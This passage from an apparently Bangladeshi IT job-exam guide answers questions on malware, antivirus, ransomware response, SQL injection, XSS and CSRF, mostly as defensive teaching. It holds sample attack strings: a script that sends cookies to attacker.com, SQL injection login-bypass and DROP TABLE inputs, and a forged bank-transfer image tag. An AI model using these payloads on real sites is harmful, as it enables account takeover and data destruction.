   ***Worm** — self-replicating, spreads over the network alone. **Botnet** — a network of infected machines ("bots") taking orders from a command-and-control server, used for DDoS, spam and credential stuffing. **Ransomware** — encrypts the victim's files and demands payment for the key. **Trojan horse** — malicious code disguised as useful software; it does not self-replicate, it relies on the user installing it. (Diagram: GeeksforGeeks, "Types of Malware".)*

12. **Malware বলতে কী বুঝানো হয়? উদাহরণসহ সংক্ষেপে বর্ণনা করুন।** *[41th BCS 2021 compact it 883 (ET: N/A)]*

Answer: Malware (malicious software) is any program or code deliberately written to damage, disrupt or gain unauthorised access to a computer system, network or data.

    Types with examples

    | Type | Description | Example |
    |---|---|---|
    | Virus | Attaches to a host file, replicates when that file runs | CIH, Melissa |
    | Worm | Standalone, spreads across networks by itself | Conficker, Blaster |
    | Trojan horse | Disguised as legitimate software; does not self-replicate | Zeus, Emotet |
    | Ransomware | Encrypts data and demands payment | WannaCry, LockBit |
    | Spyware | Secretly monitors activity and steals information | Keyloggers, Pegasus |
    | Adware | Displays unwanted advertisements, often bundled with free software | Various browser toolbars |
    | Rootkit | Hides itself and maintains privileged access | TDL4, LoJax |
    | Botnet malware | Turns the machine into a remotely controlled bot | Mirai |
    | Keylogger | Records every keystroke including passwords | — |
    | Fileless malware | Runs in memory only, leaving no file to scan | PowerShell-based attacks |

    How malware spreads
    - Phishing email attachments, malicious links and downloads, pirated and cracked software, infected USB drives, drive-by downloads from compromised websites, and exploitation of unpatched vulnerabilities.

    Protection
    - Updated antivirus and EDR, prompt patching, firewall, email filtering, avoiding pirated software, scanning removable media, least privilege, regular offline backups, and user awareness training.

   ম্যালওয়্যারের প্রকারভেদ
   ![The main malware types: virus, worm, trojan horse, ransomware, spyware, adware, rootkit and botnet](images/malware-types-gfg.webp)

   ***Malware** (malicious software) হলো যে কোনো প্রোগ্রাম যা ক্ষতি করার উদ্দেশ্যে লেখা। উদাহরণ — **Virus** (ফাইলের সঙ্গে জুড়ে ছড়ায়), **Worm** (নিজেই নেটওয়ার্কে ছড়ায়), **Trojan** (উপকারী সফটওয়্যারের ছদ্মবেশে আসে), **Ransomware** (ফাইল এনক্রিপ্ট করে মুক্তিপণ চায়), **Spyware** (গোপনে তথ্য পাঠায়), **Rootkit** (নিজেকে লুকিয়ে রাখে)। (Diagram: GeeksforGeeks, "Types of Malware".)*

13. **Define component of computer virus.** *[BREB Assistant General Manager (IT) 2021 compact it 934 (ET: N/A)]*

Answer: A computer virus is built from three functional components.

    (a) Infection mechanism (infection vector)
    - The part that finds new targets and inserts a copy of the virus into them.
    - It searches for suitable host files — executables, documents with macros, or the boot sector — and attaches the viral code, usually modifying the entry point so the virus runs first.
    - This is the only component every virus MUST have; it is what makes it a virus rather than any other malware.

    (b) Trigger (logic bomb)
    - The condition that decides WHEN the payload activates.
    - It may be a date (the Michelangelo virus activated on 6 March), a number of executions, the presence of a particular file, or a user action.
    - Until the trigger fires, the virus only spreads quietly, which maximises how far it travels before being noticed.

    (c) Payload
    - The actual damaging action: deleting or corrupting files, encrypting data, stealing information, displaying messages, opening a backdoor, or degrading performance.
    - The payload is OPTIONAL — some viruses only replicate and cause harm merely through resource consumption.

    Typical life cycle
    ```
    Dormant phase → Propagation phase → Triggering phase → Execution phase
    ```
    - Dormant: idle, waiting. Propagation: copying itself into other files. Triggering: the activation condition is met. Execution: the payload runs.

    - Some viruses add a fourth component, a concealment mechanism — encryption, polymorphism or stealth techniques — to evade antivirus detection.

14. **দুটি এন্টিভাইরাস সফটওয়্যার এর নাম লিখ।** *[BPSC Ministry of Women and Children Affairs Computer Trainer 2021 compact it 945 (ET: N/A)]*


    Answer: (Answered in English, as required for IT topics.) Two antivirus software:

    - **Kaspersky Anti-Virus**
    - **Norton AntiVirus** (NortonLifeLock, formerly Symantec)

    Other well-known antivirus software

| Product | Note |
|---|---|
| **Windows Defender / Microsoft Defender** | built into Windows, free, now a capable product |
| **Avast**, **AVG** | popular free editions |
| **Bitdefender** | consistently high detection scores in independent tests |
| **McAfee** | long-established, common on pre-installed laptops |
| **ESET NOD32** | light on system resources |
| **Malwarebytes** | strong at cleaning an already-infected machine |
| **Trend Micro**, **Sophos**, **F-Secure** | widely used in business |

    How antivirus software actually works
    - **Signature-based detection** — compares each file against a database of known malware fingerprints. Accurate for known threats, useless against new ones, and needs very frequent updates.
    - **Heuristic analysis** — looks for suspicious **code patterns** rather than an exact match, so it can catch new variants of a known family.
    - **Behavioural monitoring** — watches what a program actually **does** while running. A program that starts encrypting files in bulk is stopped, even if it has never been seen before. This is the main defence against zero-day malware.
    - **Sandboxing** — runs a suspicious file in an isolated environment and observes it safely before letting it touch the real system.
    - **Real-time (on-access) protection** — scans every file as it is opened, downloaded or executed, instead of only during a scheduled scan.
    - **Cloud lookup** — checks a file's hash against a continuously updated cloud reputation database.

    The modern successor — EDR
    - Business products are now called **EDR (Endpoint Detection and Response)**. Beyond blocking known malware they add **continuous recording** of endpoint activity, **threat hunting**, and **automated response** such as isolating an infected machine from the network.

    Points to note
    - No antivirus is sufficient on its own. It must sit alongside **patching, least privilege, backups and user awareness**.
    - Never run two real-time antivirus products at once — they interfere with each other and can leave the machine less protected, not more.

15. **কম্পিউটার ভাইরাস, ওয়ার্ম এবং ট্রোজান হর্স এর মধ্যে পার্থক্য লিখ।** *[PGCL Sub Assistant Engineer (CSE) 2021 compact it 947 (ET: BUET)]*

Answer:

    | Point | Virus | Worm | Trojan Horse |
    |---|---|---|---|
    | Self-replication | Yes, into other files | Yes, across the network | No |
    | Host file needed | Yes | No — standalone | No — it IS the program |
    | User action needed | Yes, must run the infected file | No, spreads automatically | Yes, user must install it |
    | Spread speed | Slow | Very fast | Depends on how many people are tricked |
    | Spread method | Infected files, USB, email attachment | Exploits network/OS vulnerabilities | Social engineering — disguised as useful software |
    | Main damage | Corrupts or deletes files | Consumes bandwidth and resources; installs payload | Backdoor, credential theft, spying |
    | Detection | Antivirus signature | Unusual network traffic | Behaviour monitoring |
    | Examples | CIH, Melissa | Conficker, Blaster, Morris | Zeus, Emotet, fake antivirus |

    The single distinguishing question for each
    - Virus — does it attach to another file and need that file to be run? Yes.
    - Worm — does it copy itself to other machines with no human involved? Yes.
    - Trojan — does it pretend to be something useful, and does it fail to spread on its own? Yes.

    Practical consequence for defence
    - Against viruses: antivirus and user caution with files.
    - Against worms: patching, because they exploit specific known vulnerabilities.
    - Against Trojans: user awareness and controlling what software may be installed.

   তিনটির পার্থক্য
   ![Virus, worm and trojan shown among the malware types with their distinguishing behaviour](images/malware-types-gfg.webp)

   ***Virus** — হোস্ট ফাইলের সঙ্গে জুড়ে থাকে, ব্যবহারকারী ফাইলটি চালালে তবেই ছড়ায়। **Worm** — স্বাধীন প্রোগ্রাম, নিজে নিজেই নেটওয়ার্কে ছড়িয়ে পড়ে, ব্যবহারকারীর সাহায্য লাগে না। **Trojan Horse** — ছড়ায় না, উপকারী সফটওয়্যারের ছদ্মবেশে ব্যবহারকারীকে দিয়েই ইনস্টল করায়, তারপর পেছনের দরজা খুলে দেয়। (Diagram: GeeksforGeeks, "Types of Malware".)*

16. **Write down possible threats to a computer systems and how to provide security?** *[BTRC Assistant Director (Technical) 2019 compact it 1146 (ET: N/A)]*

Answer:

    (a) Possible threats

    Malware threats
    - Virus, worm, Trojan horse, ransomware, spyware, adware, rootkit, keylogger, botnet.

    Network threats
    - DoS and DDoS, Man-in-the-Middle, packet sniffing, ARP and DNS spoofing, session hijacking, unauthorised access.

    Application and web threats
    - SQL injection, cross-site scripting, CSRF, buffer overflow, zero-day exploits.

    Human threats
    - Phishing and social engineering, insider misuse, weak or shared passwords, careless handling of data.

    Physical threats
    - Theft of equipment, unauthorised physical access, fire, flood, power failure, hardware failure.

    Data threats
    - Data breach, data loss, unauthorised modification, accidental deletion.

    (b) How to provide security

    Technical controls
    - Firewall and IPS at the network boundary and between segments.
    - Antivirus / EDR on every endpoint, kept updated.
    - Patch management — apply OS and application security updates promptly; unpatched systems are the most common entry point.
    - Encryption of data at rest and in transit.
    - Multi-factor authentication and strong password policy.
    - Access control on the principle of least privilege, with regular access review.
    - Network segmentation so a breach in one zone cannot spread.
    - Email and web filtering.
    - Regular backups, following the 3-2-1 rule with tested restores and at least one offline copy.

    Physical controls
    - Locked server rooms, biometric access, CCTV, UPS and generator, fire suppression, environmental monitoring.

    Administrative controls
    - Written security policy, user awareness training, incident response plan, regular VAPT and audit, vendor security assessment, and a documented disaster recovery plan.

    - Guiding principle: defence in depth. No single control is sufficient, so layers are combined so that the failure of one does not expose the whole system.

17. **What protection do you provide for your computer from malware?** *[Bangladesh Bank Assistant Programmer 2019 compact it 1155 (ET: DU)]*

Answer: Malware protection works best as several layers, not one product.

    (a) Software protection
    - Install antivirus / anti-malware and keep its definitions updated automatically. Enable real-time scanning.
    - Enable the firewall — the built-in Windows or Linux firewall catches outbound connections a Trojan makes to its controller.
    - Keep everything patched — the operating system, browser, Java, PDF reader and Office. Most infections exploit a vulnerability for which a patch already existed.
    - Use a modern browser with safe-browsing enabled and an ad/script blocker.

    (b) Safe usage habits
    - Do not open unexpected email attachments or links, even from a known sender — their account may be compromised.
    - Download software only from official sources. Never use cracked or pirated software; it is one of the most common malware carriers.
    - Scan USB drives before opening them, and disable autorun.
    - Verify before enabling macros in Office documents.
    - Check the URL before entering credentials.

    (c) System configuration
    - Run as a standard user, not administrator, for daily work. Malware then cannot install system-wide.
    - Enable UAC so privilege elevation requires explicit approval.
    - Disable unnecessary services and ports.
    - Use strong unique passwords with a password manager, and enable multi-factor authentication.
    - Encrypt the disk so data is protected if the machine is stolen.

    (d) Backup and recovery
    - Keep regular backups, with at least one copy offline or immutable. This is the only reliable defence against ransomware.
    - Test restores periodically — an untested backup is only an assumption.

    (e) Monitoring
    - Watch for symptoms: sudden slowness, unexpected pop-ups, unknown programs starting, high disk or network activity, and disabled antivirus.

    - The most effective single measure remains prompt patching combined with not running unknown software — technology cannot fully compensate for a user who chooses to run a malicious file.

18. **Describe five types of malware threats and mention five known countermeasures.** *[Combined 3 Banks Assistant Programmer 2018 compact it 1197-1198 (ET: N/A)]*

Answer:

    (a) Five types of malware threat

    1. Virus
    - Attaches itself to a legitimate file and replicates when that file is executed. Corrupts or deletes data.
    - Requires user action and a host file. Example: CIH, Melissa.

    2. Worm
    - A standalone program that copies itself across networks automatically by exploiting vulnerabilities, with no user involvement.
    - Consumes bandwidth heavily and spreads extremely fast. Example: Conficker, Blaster.

    3. Trojan horse
    - Disguised as legitimate software so the user installs it voluntarily. Does not self-replicate.
    - Opens backdoors, steals credentials, logs keystrokes. Example: Zeus, Emotet.

    4. Ransomware
    - Encrypts the victim's data and demands payment for the key. Modern variants also steal the data first and threaten to publish it.
    - Example: WannaCry, LockBit.

    5. Spyware / Keylogger
    - Secretly monitors the user, recording keystrokes, screenshots, browsing history and credentials, and sends them to the attacker.
    - Often bundled with free software. Example: various banking keyloggers, Pegasus.

    (b) Five known countermeasures

    1. Antivirus and EDR with real-time protection
    - Signature, heuristic and behavioural detection on every endpoint, with automatic definition updates.

    2. Patch management
    - Prompt application of OS and software security updates. Worms and most exploits depend on a known unpatched vulnerability.

    3. Firewall and network segmentation
    - Blocks unauthorised inbound access and outbound command-and-control traffic; segmentation limits how far malware can spread after a breach.

    4. Regular offline backups with tested restores
    - The 3-2-1 rule: three copies, two media types, one off-site. This is the only reliable recovery from ransomware.

    5. User awareness training and least privilege
    - Most malware arrives through a person opening something. Training plus running users as non-administrators prevents both the initial click and the system-wide installation that would follow.

    - Additional controls: email and web filtering, application whitelisting, multi-factor authentication, disabling macros by default, and removable media control.

   Five types, five answers
   ![The malware families — virus, worm, trojan, ransomware, spyware, rootkit, adware, botnet](images/malware-types-gfg.webp)

   *Five types: **virus, worm, trojan, ransomware, spyware**. Five countermeasures: updated **anti-malware** with real-time scanning; **patching** the OS and applications promptly; **email and web filtering** to stop the delivery; **least privilege** so malware cannot install itself system-wide; and **offline, tested backups**, which are the only reliable answer to ransomware. (Diagram: GeeksforGeeks, "Types of Malware".)*

19. **Define ransomware attack.** *[NESCO Manager (Software) 2018 compact it 1209 (ET: N/A)]*

Answer: A ransomware attack is a cyber attack in which malware encrypts the victim's files or locks the entire system, making the data inaccessible, and the attacker then demands a ransom — usually in cryptocurrency — in exchange for the decryption key.

    How the attack proceeds
    - Infection — arrives through a phishing attachment, a malicious link, an unpatched vulnerability, or a compromised RDP session with a weak password.
    - Establish and spread — gains persistence and moves laterally across the network to maximise damage.
    - Exfiltrate — modern ransomware steals the data BEFORE encrypting it.
    - Encrypt — files are encrypted with strong cryptography, and shadow copies and backups are deleted.
    - Extort — a ransom note appears demanding payment, usually with a deadline.

    Types
    - Crypto ransomware — encrypts files (the common form).
    - Locker ransomware — locks the whole screen or device without encrypting files.
    - Double extortion — encrypt AND threaten to publish the stolen data, so backups alone do not remove the leverage.
    - RaaS (Ransomware as a Service) — kits sold to less skilled criminals, which is why attack volume has grown so fast.

    Impact
    - Operational shutdown, financial loss, data breach, regulatory penalties and reputational damage.

    Prevention and response
    - Prevention: offline and immutable backups with tested restores, prompt patching, email filtering, EDR, network segmentation, least privilege, MFA, and disabling unnecessary RDP.
    - Response: isolate infected machines immediately, do not pay, identify the strain, restore from clean backups, patch the entry point, reset credentials and report to the authorities.

20. **c) What is a computer virus? Name of the two software that are used to prevent the virus.** *[Ministry of Finance Programmer 2013 compact it 1272 (ET: N/A)]*

Answer:

    (a) Computer virus
    - A malicious program that attaches itself to a legitimate file or program and replicates by copying itself into other files, damaging data or disrupting the system.
    - It cannot execute on its own — the infected host file must be run first.
    - VIRUS stands for Vital Information Resources Under Seize.
    - Types: boot sector virus, file infector, macro virus, polymorphic virus, resident virus, multipartite virus.
    - Symptoms: slow performance, frequent crashes, unexpected pop-ups, files changing size or disappearing, and unusually high disk activity.

    (b) Two software used to prevent viruses
    - Kaspersky Anti-Virus
    - Norton Antivirus (Symantec)

    Other antivirus software
    - Windows Defender (built into Windows), Avast, AVG, Bitdefender, McAfee, ESET NOD32, Malwarebytes, Trend Micro, Sophos.

    How antivirus prevents infection
    - Real-time scanning of files as they are opened, downloaded or executed.
    - Signature detection against a database of known malware, updated frequently.
    - Heuristic and behavioural analysis to catch new and modified variants.
    - Quarantine and removal of infected files.
    - Web and email protection, blocking malicious sites and attachments before they reach the user.


21. **Ransomware Incident Response: If a bank's branches experience a ransomware attack, outline the step-by-step actions an IT personnel / cybersecurity administrator should take.** *[Combined Bank Assistant Network Engineer 16-10-2026]*

    Answer: If a ransomware attack strikes bank branches, IT personnel must immediately contain the spread, preserve evidence, neutralize the threat, and restore critical banking services following standard incident response phases:

    - Step 1: Immediate Isolation and Containment
      - Disconnect affected workstations and branch servers from the local network and WAN immediately (unplug Ethernet cables and disable Wi-Fi) to halt lateral movement.
      - Block WAN/VPN connections between the affected branches, central data center, and Core Banking System (CBS) to protect core databases.
      - Do not shut down or reboot compromised machines immediately; keep them powered on to preserve volatile RAM memory for forensic analysis.
    - Step 2: Triage and Threat Assessment
      - Identify the ransomware variant, encrypted file extensions, and ransom note.
      - Inspect firewall and proxy logs to identify Command-and-Control (C2) server IPs and block them at perimeter firewalls.
      - Check Active Directory domain controllers, backup servers, and shared network storage for signs of compromise.
    - Step 3: Eradication and Mitigation
      - Terminate rogue processes and disable compromised domain/user credentials across Active Directory.
      - Quarantine and wipe infected endpoint systems completely using clean OS images.
      - Patch the entry vulnerability (e.g. vulnerable VPN gateway, phishing attachment, or unpatched RDP port).
    - Step 4: Recovery and Restoration
      - Verify that existing data backups (offline, immutable, or air-gapped) are uninfected and intact before restoring.
      - Rebuild branch systems from verified golden images and restore database transaction data up to the last known clean recovery point.
      - Bring systems online in an isolated testing VLAN first to verify stability before reconnecting to the core banking network.
    - Step 5: Post-Incident Activity and Reporting
      - Report the incident to executive management, the CERT/SOC team, and regulatory authorities (Bangladesh Bank Cyber Security Alert/BGD e-GOV CIRT).
      - Document lessons learned, strengthen endpoint detection and response (EDR), and implement mandatory multi-factor authentication.

   Responding to ransomware
   ![The malware families including ransomware, which encrypts the victim's files and demands payment](images/malware-types-gfg.webp)

   *Order matters in the response: **isolate** the affected branches from the network immediately; **do not power off** (memory may hold keys); **identify** the variant and the entry point; **notify** management, the regulator and law enforcement; **restore** from the newest clean offline backup after rebuilding the hosts; **do not pay**; then close the hole that let it in and review backups, segmentation and MFA. (Diagram: GeeksforGeeks, "Types of Malware".)*

## Web Security Vulnerabilities (21)

1. **Describe the SQL Injection and Cross-Site Scripting (XSS) web security threats and suggest preventive measures for each.** *[Officer (IT) 31 Jul 2026 bscs 02 (ET: N/A)]*

Answer:

   (a) SQL Injection
   - A vulnerability where an attacker inserts malicious SQL into a user input field, so the database executes commands the developer never intended. It happens whenever user input is concatenated directly into a query string.

   Example
   ```php
   // Vulnerable code
   $query = "SELECT * FROM users WHERE user_id = '$id'";

   // Attacker enters:  1' OR '1'='1
   // Query becomes:
   SELECT * FROM users WHERE user_id = '1' OR '1'='1'
   ```
   - The condition is always true, so every user record is returned instead of one.

   Impact: authentication bypass, reading the whole database, modifying or deleting records, and in some configurations executing OS commands.

   Prevention
   - Parameterised queries / prepared statements — the single most effective fix. Input is treated strictly as DATA, never as code.
   - Stored procedures with parameters.
   - Whitelist input validation — accept only the expected format.
   - ORM frameworks (Hibernate, Entity Framework) that generate safe queries.
   - Least-privilege database account — the web application must never connect as `root` or `sa`.
   - Generic error messages, so the database structure is not revealed.
   - Web Application Firewall as an additional layer.

   (b) Cross-Site Scripting (XSS)
   - A vulnerability where an attacker injects malicious script into a web page, which then executes in ANOTHER user's browser with that user's privileges.

   Example
   ```html
   <!-- Attacker submits this as a comment -->
   <script>fetch('http://attacker.com/steal?c='+document.cookie)</script>
   ```
   - Every visitor who loads the page sends their session cookie to the attacker.

   Types: Stored (script saved in the database and served to every visitor), Reflected (script comes back in the response to a crafted link), DOM-based (client-side JavaScript writes unsafe data into the DOM).

   Impact: session cookie theft and account takeover, defacement, keylogging, phishing, and redirecting users to malicious sites.

   Prevention
   - Output encoding — HTML-encode all untrusted data before rendering. `<` becomes `&lt;`, so the browser displays it instead of executing it.
   - Input validation and sanitisation using a proven library such as DOMPurify.
   - Content Security Policy (CSP) — restricts which scripts the browser may execute.
   - HttpOnly cookies — JavaScript cannot read them, so stolen scripts cannot steal the session.
   - Avoid `innerHTML` and `eval()`; use `textContent` instead.

   - Key distinction: SQL injection targets the SERVER's database; XSS targets ANOTHER USER's browser.

   Two of the oldest web attacks
   ![An SQL injection attack: malicious SQL typed into a web form becomes part of the application's query and returns data the attacker should never see](images/sql-injection-gfg.webp)

   ***SQL injection** happens because the application builds its query by **pasting user input into a string**. Typing `' OR '1'='1' --` into the username box turns the WHERE clause always-true and logs the attacker in. Prevention: **parameterised queries / prepared statements** (the real fix), input validation, stored procedures, least-privilege database accounts, and a WAF as a second layer. (Diagram: GeeksforGeeks, "SQL Injection".)*

   ![A cross-site scripting attack: the attacker's script is stored by the server and then served to other users' browsers, where it runs with the victim's session](images/xss-attack-gfg.webp)

   ***XSS** is the same mistake one layer up: untrusted input is written into the **page** instead of the query, so the attacker's `<script>` runs in the victim's browser and can steal the session cookie. Prevention: **output encoding** for the context, input validation, `HttpOnly` cookies, and a Content Security Policy. (Diagram: GeeksforGeeks, "Cross Site Scripting (XSS)".)*

2. **Explain the vulnerability of SQL Injection. How can it be prevented?** *[Combined Bank Officer (IT) 09.05.2026 debug it (ET: N/A)]*

Answer:

   The vulnerability
   - SQL injection exists when an application builds a SQL query by concatenating user input directly into the query string. The database cannot tell where the developer's instruction ends and the user's data begins, so specially crafted input becomes executable SQL.

   Classic example — login bypass
   ```sql
   -- Intended query
   SELECT * FROM users WHERE username = '<input>' AND password = '<input>'

   -- Attacker enters username:  ' OR '1'='1' --
   SELECT * FROM users WHERE username = '' OR '1'='1' --' AND password = ''
   ```
   - `'1'='1'` is always true and `--` comments out the password check, so the attacker logs in with no password at all.

   Types of SQL injection
   - Error-based — deliberately triggers database errors to reveal table and column names.
   - Union-based — uses `UNION SELECT` to pull data from other tables into the result set.
   - Blind boolean-based — infers data from whether the page behaves differently for true and false conditions.
   - Blind time-based — uses `SLEEP()` and measures response time to extract data one bit at a time.

   Impact
   - Authentication bypass, full database disclosure including password hashes and card data, data modification or deletion, privilege escalation, and in some setups OS command execution.

   Prevention
   - Prepared statements with bound parameters — the definitive fix:
   ```php
   $stmt = $pdo->prepare("SELECT * FROM users WHERE username = ? AND password = ?");
   $stmt->execute([$username, $password]);
   ```
   - Stored procedures with parameters, not dynamic SQL inside them.
   - Whitelist input validation — restrict to the expected type, length and character set.
   - Escape any input that genuinely cannot be parameterised, such as a table name chosen from a fixed allowed list.
   - Least privilege for the database account.
   - Generic error messages and detailed logging server-side only.
   - WAF and regular vulnerability scanning as defence in depth.

   Where the injection happens
   ![SQL injection: user input becomes executable SQL because the application concatenates it into the query](images/sql-injection-gfg.webp)

   *The vulnerability is **not in SQL** — it is in concatenating untrusted text into a query. A prepared statement sends the query shape and the data **separately**, so input can never change the structure of the statement, however it is written. That single change removes the whole class of attack. (Diagram: GeeksforGeeks, "SQL Injection".)*

3. **What is Cross site script and SQL injection?** *[Islami Bank PLC Quality Assurance (QA) Engineer 14.03.2025 compact it 1333 (ET: BUET)]*

Answer:

   Cross-Site Scripting (XSS)
   - Injecting malicious JavaScript into a web page so that it executes in other users' browsers.
   - Three types: stored (saved in the database), reflected (returned in the response to a crafted URL), DOM-based (introduced by client-side JavaScript).
   - Impact: session cookie theft, account takeover, defacement, phishing.
   - Prevention: output encoding, input sanitisation, Content Security Policy, HttpOnly cookies.

   SQL Injection
   - Injecting malicious SQL into an input field so the database executes unintended commands.
   - Impact: authentication bypass, full data disclosure, data modification or deletion.
   - Prevention: parameterised queries, stored procedures, input validation, least-privilege database accounts.

   Comparison

   | Point | XSS | SQL Injection |
   |---|---|---|
   | Target | Another USER's browser | The SERVER's database |
   | Injected language | JavaScript / HTML | SQL |
   | Executes on | Client side | Server side |
   | Data at risk | Session cookies, user credentials, page content | The entire database |
   | Main prevention | Output encoding, CSP | Parameterised queries |

   - Both appear in the OWASP Top 10 and both have the same root cause: untrusted input being treated as code instead of data.

   Both in one picture
   ![SQL injection reaching the database through a web form](images/sql-injection-gfg.webp)

   ***SQL injection** targets the **database** — injected SQL changes the query. **XSS** targets other **users' browsers** — injected script runs in their session. Both come from the same root cause: untrusted input used without separating data from code. (Diagram: GeeksforGeeks, "SQL Injection".)*

   ![Cross-site scripting: the stored script runs in the browser of every user who views the page](images/xss-attack-gfg.webp)

   *Remember the targets: SQLi hits the server's data, XSS hits the other users. (Diagram: GeeksforGeeks, "Cross Site Scripting (XSS)".)*

4. **What is CSRF attack?** *[Islami Bank PLC Quality Assurance (QA) Engineer 14.03.2025 compact it 1333 (ET: BUET)]*

Answer: CSRF (Cross-Site Request Forgery) is an attack that tricks a logged-in user's browser into sending an unwanted, authenticated request to a website, so an action is performed without the user's knowledge or consent.

   Why it works
   - Browsers automatically attach the session cookie to every request to a site, regardless of which page triggered the request.
   - The server sees a valid session cookie and cannot tell that the user did not intend the action.

   How the attack proceeds
   ```
   CROSS-SITE REQUEST FORGERY (CSRF)

   1. The user logs in to bank.com. The browser now holds a valid session cookie.

   2. Without logging out, the user visits the attacker's page.

   3. That page contains a hidden form (or an <img> tag) that auto-submits:
           POST https://bank.com/transfer?to=attacker&amount=50000

   4. The BROWSER automatically attaches the bank.com cookie to that request,
      because cookies are sent on every request to that domain.

   5. bank.com sees a perfectly valid, authenticated request and executes it.

   The core problem: the server authenticates the BROWSER, not the USER'S INTENT.

   DEFENCE
     - A unique, unpredictable CSRF token in every state-changing form,
       checked on the server
     - SameSite=Strict or Lax on the session cookie
     - Re-authentication or an OTP for sensitive actions
     - Never use GET for an action that changes data
   ```

   Example
   ```html
   <!-- On the attacker's page -->
   <img src="https://bank.com/transfer?to=attacker&amount=50000">
   ```
   - Merely loading the attacker's page causes the victim's browser to send the transfer request with the victim's cookie attached.

   Prevention
   - CSRF token (synchroniser token) — the server embeds a random, unpredictable token in every form. A forged request from another site cannot know it. This is the primary defence.
   - SameSite cookie attribute — `SameSite=Strict` sends the cookie only for requests originating from the same site; `SameSite=Lax` allows it for top-level navigation only. This blocks most CSRF automatically.
   - Verify the Origin and Referer headers.
   - Re-authentication or OTP for sensitive actions such as fund transfer.
   - Use POST, not GET, for state-changing actions — a GET can be triggered by a simple `<img>` tag.
   - Double-submit cookie pattern where a token cannot be stored server-side.

   - Note: an XSS vulnerability defeats all CSRF protection, because injected script runs on the site itself and can simply read the token. XSS must be fixed first.

   The forged request
   ![A cross-site request forgery attack: a victim who is already logged in is tricked into sending a state-changing request that the server accepts as genuine](images/csrf-attack-gfg.webp)

   *CSRF abuses the fact that the browser attaches the session cookie **automatically** to every request to a site. The attacker gets the logged-in victim to load a page that silently submits a request — change the password, transfer money — and the server sees a perfectly authenticated request. Prevention: a per-session **anti-CSRF token** in every state-changing form, `SameSite` cookies, checking the Origin/Referer header, and re-authentication for sensitive actions. (Diagram: GeeksforGeeks, "Cross Site Request Forgery (CSRF)".)*

5. **What is CSRF and XSS?** *[DESCO Sub-Assistant Engineer 20.06.2025 compact it 1361 (ET: BUET)]*

Answer:

   XSS (Cross-Site Scripting)
   - Injecting malicious script into a web page so it runs in another user's browser.
   - The attacker STEALS data or hijacks the session by running code as the victim.
   - Types: stored, reflected, DOM-based.
   - Prevention: output encoding, input sanitisation, Content Security Policy, HttpOnly cookies.

   CSRF (Cross-Site Request Forgery)
   - Tricking a logged-in user's browser into performing an unwanted action on a site where they are authenticated.
   - The attacker does not steal anything — they cause the victim to ACT.
   - Prevention: CSRF tokens, SameSite cookies, Origin/Referer checking, re-authentication for sensitive operations.

   Key differences

   | Point | XSS | CSRF |
   |---|---|---|
   | What the attacker does | Runs their own script on the site | Makes the victim send a legitimate-looking request |
   | Requires the victim to be logged in | Not necessarily | Yes, essential |
   | Attacker sees the response | Yes | No — it is a blind, one-way attack |
   | Root cause | Untrusted input rendered as code | Server trusting the session cookie alone |
   | Main defence | Output encoding + CSP | CSRF token + SameSite cookie |
   | Scope of damage | Read AND write as the victim | Write only |

   - Relationship: XSS is the more severe of the two, because a successful XSS attack can bypass every CSRF defence by reading the token directly from the page.

   Two attacks that are often confused
   ![A CSRF attack, in which the victim's browser is tricked into sending an authenticated state-changing request](images/csrf-attack-gfg.webp)

   ***CSRF** makes the **victim's browser send a request** the victim did not intend — it exploits the site's trust in the user. **XSS** makes the **victim's browser run the attacker's script** — it exploits the user's trust in the site. CSRF needs no script injection at all; XSS, once present, defeats most CSRF defences, because the script can read the token. (Diagram: GeeksforGeeks, "Cross Site Request Forgery (CSRF)".)*

6. **What is SQL Injection? How to Prevent against SQL Injection Attacks?** *[RAKUB Programmer (PO) 12.10.2021 compact it 853-854 (ET: N/A)], [RAKUB Maintenance Engineer (PO) 05.10.2021 compact it 857 (ET: N/A)], [Dhaka WASA Assistant Maintenance Engineer (Network) 04.07.2025 compact it 1439 (ET: BUET)]*

Answer: SQL injection is a web attack in which malicious SQL statements are inserted into an application's input fields and executed by the backend database, allowing an attacker to view, modify or delete data they should not be able to reach.

   Root cause
   - User input concatenated directly into a SQL string, so the database cannot distinguish the developer's command from the attacker's data.

   Example
   ```sql
   -- Vulnerable
   "SELECT * FROM users WHERE id = " + userInput

   -- Attacker input:  1; DROP TABLE users; --
   SELECT * FROM users WHERE id = 1; DROP TABLE users; --
   ```

   Prevention techniques

   1. Prepared statements / parameterised queries — the primary defence
   ```java
   PreparedStatement ps = conn.prepareStatement("SELECT * FROM users WHERE id = ?");
   ps.setInt(1, userId);
   ```
   - The SQL structure is fixed before the input is supplied, so input can never change the query's meaning.

   2. Stored procedures with parameters, avoiding dynamic SQL inside the procedure body.

   3. Input validation (whitelisting) — enforce type, length, format and allowed character set. Reject rather than sanitise where possible.

   4. Escaping special characters — only where parameterisation is genuinely impossible, and using the database driver's own escaping function.

   5. Principle of least privilege — the application's database account should have only the permissions it needs, never DROP or administrative rights.

   6. Generic error messages — never expose SQL errors, table names or stack traces to the user.

   7. ORM frameworks — Hibernate, Entity Framework and Django ORM generate parameterised queries by default.

   8. Web Application Firewall — blocks known injection patterns as an additional layer.

   9. Regular security testing — automated scanning and manual penetration testing, plus code review focused on query construction.

   - The single most important point: validation and escaping are secondary. Parameterised queries are the real fix, because they remove the possibility of input being interpreted as code at all.

   How the attack gets in
   ![An SQL injection attack passing malicious SQL through a web form into the database](images/sql-injection-gfg.webp)

   *Prevention, in the order that matters: **prepared statements with bound parameters**; **input validation** by whitelist; **stored procedures** that do not themselves concatenate; **least privilege** so the web user cannot DROP or read other schemas; **hide detailed error messages**, which otherwise hand the attacker the schema; and a **WAF** plus regular testing as defence in depth. (Diagram: GeeksforGeeks, "SQL Injection".)*

7. **(b) Explain XSS and CSRF (how do you prevent these attacks).** *[Titas Gas Assistant Engineer (CSE) 24.05.2024 compact it 415 (ET: BUET)]*

Answer:

   (a) XSS — Cross-Site Scripting
   - The attacker injects malicious JavaScript into a web page; when another user loads the page, the script runs in their browser with their session.

   Types
   - Stored XSS — the script is saved on the server (in a comment, profile field or forum post) and served to every visitor. The most dangerous.
   - Reflected XSS — the script travels in a crafted URL and is echoed back in the response. Requires the victim to click the link.
   - DOM-based XSS — client-side JavaScript writes untrusted data into the DOM without sanitising it.

   Prevention
   - Output encoding — encode data for the context it appears in (HTML body, attribute, JavaScript, URL). This is the primary fix.
   - Input sanitisation with a maintained library such as DOMPurify; never write your own filter.
   - Content Security Policy (CSP) — instruct the browser to run scripts only from approved sources, which blocks injected inline script.
   - HttpOnly cookies — prevents JavaScript from reading the session cookie.
   - Avoid `innerHTML`, `document.write()` and `eval()`; use `textContent`.
